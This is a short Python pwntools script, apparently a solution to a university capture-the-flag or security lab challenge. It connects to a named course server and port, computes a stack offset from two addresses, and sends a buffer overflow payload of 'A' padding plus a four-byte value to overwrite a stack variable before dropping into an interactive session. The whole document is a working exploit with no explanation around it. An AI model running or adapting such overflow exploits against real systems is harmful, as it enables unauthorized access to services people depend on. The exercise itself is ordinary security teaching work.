from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23151

s = remote(SERVER, PORT, timeout=9999)

offset = 0xffffcf8c - 0xffffcf0c

payload = b'A' * offset + b'\x01\x00\x00\x00'

s.sendline(payload)

s.interactive()